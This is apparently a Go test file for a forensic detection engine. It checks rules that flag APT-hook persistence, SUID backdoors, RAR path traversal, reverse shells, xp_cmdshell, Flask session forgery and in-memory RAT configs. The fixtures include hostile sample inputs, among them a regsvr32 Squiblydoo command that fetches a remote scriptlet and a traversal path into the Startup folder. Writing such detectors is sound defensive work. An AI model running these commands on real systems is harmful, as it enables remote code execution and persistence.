package detect

import (
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestSherlockGapWave1Rules(t *testing.T) {
	now := time.Date(2026, 4, 7, 17, 20, 0, 0, time.UTC)

	t.Run("linux_apt_hook_persistence", func(t *testing.T) {
		r := linuxAPTHookPersistenceRule{}
		evs := []model.Event{
			{ID: "e1", CaseID: "c1", Host: "srv", EventType: "linux_persistence_entry", FilePath: "/etc/apt/apt.conf.d/conf", CommandLine: "bash -c 'nohup /usr/bin/helper > /dev/null 2>&1 &'", Extra: map[string]string{"persistence_type": "apt_hook", "apt_hook_directive": "DPkg::Post-Invoke", "suspicious_apt_hook": "true", "suspicious_apt_hook_reasons": "shell_wrapper,nohup_background"}},
			{ID: "e2", CaseID: "c1", Host: "srv", EventType: "linux_persistence_entry", FilePath: "/etc/apt/apt.conf.d/20dbus", CommandLine: "/usr/bin/dbus-send", Extra: map[string]string{"persistence_type": "apt_hook", "suspicious_apt_hook": "false"}},
		}
		got := r.Evaluate(evs)
		if len(got) != 1 || got[0].Severity != model.SeverityHigh {
			t.Fatalf("expected 1 high finding, got %+v", got)
		}
	})

	t.Run("gnome_tracker_staging", func(t *testing.T) {
		r := gnomeTrackerSuspiciousStagingRule{}
		evs := []model.Event{
			{ID: "t1", CaseID: "c1", Host: "ws", EventType: eventGnomeTrackerIndexedFile, FilePath: "/home/dev/archive_logs.zip", Extra: map[string]string{"suspicious_staging_hint": "true"}},
			{ID: "t2", CaseID: "c1", Host: "ws", EventType: eventGnomeTrackerIndexedFile, FilePath: "/home/dev/notes.txt", Extra: map[string]string{}},
		}
		got := r.Evaluate(evs)
		if len(got) != 1 || got[0].Severity != model.SeverityMedium {
			t.Fatalf("expected 1 medium finding, got %+v", got)
		}
	})

	t.Run("bodyfile_exfil_burst", func(t *testing.T) {
		r := bodyfileMassAccessBurstRule{}
		evs := []model.Event{
			{ID: "b1", CaseID: "c1", Host: "srv", Timestamp: now, EventType: eventBodyfileMassAccessBurst, Extra: map[string]string{"burst_file_count": "250", "burst_root_prefix": "/home/dev/Documents", "burst_window_seconds": "2", "nearby_staging_tools": "/usr/bin/zip,/usr/bin/curl"}},
		}
		got := r.Evaluate(evs)
		if len(got) != 1 || got[0].Severity != model.SeverityHigh {
			t.Fatalf("expected 1 high finding with nearby tools, got %+v", got)
		}
	})

	t.Run("nonstandard_suid", func(t *testing.T) {
		r := linuxNonStandardSUIDRule{}
		evs := []model.Event{
			{ID: "s1", CaseID: "c1", Host: "srv", EventType: eventLinuxSUIDBinary, FilePath: "/usr/bin/custom_backdoor", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "s2", CaseID: "c1", Host: "srv", EventType: eventLinuxSUIDBinary, FilePath: "/usr/bin/sudo", Extra: map[string]string{}},
		}
		got := r.Evaluate(evs)
		if len(got) != 1 {
			t.Fatalf("expected 1 finding, got %d", len(got))
		}
	})

	t.Run("archive_ads_traversal", func(t *testing.T) {
		r := archiveADSTraversalExploitRule{}
		evs := []model.Event{
			{ID: "a1", CaseID: "c1", EventType: eventArchiveSuspiciousEntry, FilePath: "cv.rar", Extra: map[string]string{"archive_format": "rar5", "entry_name": "cv.pdf", "ads_stream": `..\..\Startup\run.lnk`, "path_traversal": "true", "ads_detected": "true", "high_risk_target": "true", "cve_hint": "CVE-2025-8088"}},
		}
		got := r.Evaluate(evs)
		if len(got) != 1 || got[0].Severity != model.SeverityCritical {
			t.Fatalf("expected 1 critical finding, got %+v", got)
		}
	})

	t.Run("pcap_revshell_tds_flask", func(t *testing.T) {
		r1 := pcapCleartextReverseShellRule{}
		f1 := r1.Evaluate([]model.Event{{ID: "n1", CaseID: "c1", Timestamp: now, EventType: "tcp_reverse_shell", NetworkSource: "10.0.0.5", NetworkDest: "10.0.0.1", NetworkDestPort: 4444, CommandLine: "whoami", Extra: map[string]string{"cleartext_reverse_shell": "true", "shell_os_hint": "windows"}}})
		if len(f1) != 1 || f1[0].Severity != model.SeverityCritical {
			t.Fatalf("expected 1 critical revshell finding, got %+v", f1)
		}
		r2 := pcapMSSQLXPCmdShellRule{}
		f2 := r2.Evaluate([]model.Event{{ID: "n2", CaseID: "c1", Timestamp: now, EventType: model.EventNetworkConnection, NetworkSource: "10.0.0.2", NetworkDest: "10.0.0.10", NetworkDestPort: 1433, CommandLine: "dir C:\\", Extra: map[string]string{"application": "mssql_tds", "mssql_xp_cmdshell": "true", "mssql_attack_patterns": "xp_cmdshell"}}})
		if len(f2) != 1 || f2[0].Severity != model.SeverityCritical {
			t.Fatalf("expected 1 critical tds finding, got %+v", f2)
		}
		r3 := pcapFlaskSessionForgeryRule{}
		f3 := r3.Evaluate([]model.Event{{ID: "n3", CaseID: "c1", Timestamp: now, EventType: model.EventWebRequest, Extra: map[string]string{"http_flask_session": "true", "cve_hint": "CVE-2023-27524", "http_host": "10.0.0.10:8088", "cookie_user_id": "1"}}})
		if len(f3) != 1 || f3[0].Severity != model.SeverityHigh {
			t.Fatalf("expected 1 high flask finding, got %+v", f3)
		}
	})

	t.Run("memory_rat_and_script_threat", func(t *testing.T) {
		r1 := memoryCarvedRATConfigRule{}
		f1 := r1.Evaluate([]model.Event{
			{ID: "m1", CaseID: "c1", EventType: eventMemoryRATConfig, Extra: map[string]string{"rat_family": "AsyncRAT", "rat_version": "0.5.7B", "c2_host": "198.51.100.10", "c2_port": "6606", "memory_offset": "0x1000"}},
			{ID: "m2", CaseID: "c1", EventType: eventMemoryCarvedScript, Extra: map[string]string{"script_language": "powershell", "xor_key": "0x42", "script_sha256": "abc123", "script_indicators": "-bxor,DownloadFile", "memory_offset": "0x2000"}},
		})
		if len(f1) != 2 {
			t.Fatalf("expected 2 memory deep-carve findings, got %d", len(f1))
		}
		r2 := scriptClickFixEtherHidingSquiblydooRule{}
		f2 := r2.Evaluate([]model.Event{
			{ID: "p1", CaseID: "c1", Host: "ws", Timestamp: now, EventType: model.EventProcessCreate, CommandLine: `regsvr32 /s /n /u /i:http://198.51.100.5/stage.sct scrobj.dll`},
		})
		if len(f2) != 1 {
			t.Fatalf("expected 1 squiblydoo finding, got %d", len(f2))
		}
	})
}
